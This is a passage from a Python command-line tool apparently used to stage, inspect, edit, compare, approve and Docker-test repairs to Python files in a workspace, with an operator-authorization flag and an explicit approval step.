    stage.add_argument("--root", type=Path, default=DEFAULT_ROOT)
    stage.add_argument("--operator-authorized", action="store_true")
    approve = commands.add_parser("approve", help="Explicitly approve a proposed repair")
    approve.add_argument("--workspace-id", required=True)
    approve.add_argument("--repair-id", required=True)
    approve.add_argument("--reason", required=True)
    approve.add_argument("--root", type=Path, default=DEFAULT_ROOT)
    approve.add_argument("--operator-authorized", action="store_true")
    inspect_cmd = commands.add_parser("inspect", help="Statically inspect staged Python files")
    inspect_cmd.add_argument("--workspace-id", required=True)
    inspect_cmd.add_argument("--root", type=Path, default=DEFAULT_ROOT)
    edit = commands.add_parser("edit", help="Replace one candidate file from a UTF-8 text file")
    edit.add_argument("--workspace-id", required=True)
    edit.add_argument("--file", required=True)
    edit.add_argument("--text-file", type=Path, required=True)
    edit.add_argument("--description", required=True)
    edit.add_argument("--root", type=Path, default=DEFAULT_ROOT)
    edit.add_argument("--operator-authorized", action="store_true")
    compare = commands.add_parser("compare", help="Print original-versus-candidate diff")
    compare.add_argument("--workspace-id", required=True)
    compare.add_argument("--file", required=True)
    compare.add_argument("--root", type=Path, default=DEFAULT_ROOT)
    test = commands.add_parser("test", help="Run candidate unittest suite in restricted Docker")
    test.add_argument("--workspace-id", required=True)
    test.add_argument("--root", type=Path, default=DEFAULT_ROOT)
    test.add_argument("--operator-authorized", action="store_true")
    test.add_argument("--timeout", type=int, default=120)
    args = parser.parse_args()
    if args.command == "self-test":
        self_test()
        return 0
    lab = RehabilitationWorkspace(args.root)
    if args.command == "stage":
        result = lab.stage(args.source, case_id=args.case_id, operator_authorized=args.operator_authorized)
    elif args.command == "inspect":
        result = lab.inspect(args.workspace_id)
    elif args.command == "edit":
        result = lab.replace_file(
            args.workspace_id, args.file, args.text_file.read_text(encoding="utf-8"),
            description=args.description, operator_authorized=args.operator_authorized,
        )
    elif args.command == "approve":
        result = lab.approve_repair(args.workspace_id, args.repair_id,
                                    operator_authorized=args.operator_authorized,
                                    approval_reason=args.reason)
    elif args.command == "compare":
        print(lab.compare(args.workspace_id, args.file), end="")
        return 0
    else:
        result = lab.validate_docker(
            args.workspace_id, operator_authorized=args.operator_authorized,
            timeout_seconds=args.timeout,
        )
    print(json.dumps(result, indent=2, ensure_ascii=False))
    return 0 if args.command != "test" or result.get("passed") else 1


if __name__ == "__main__":
    raise SystemExit(main())
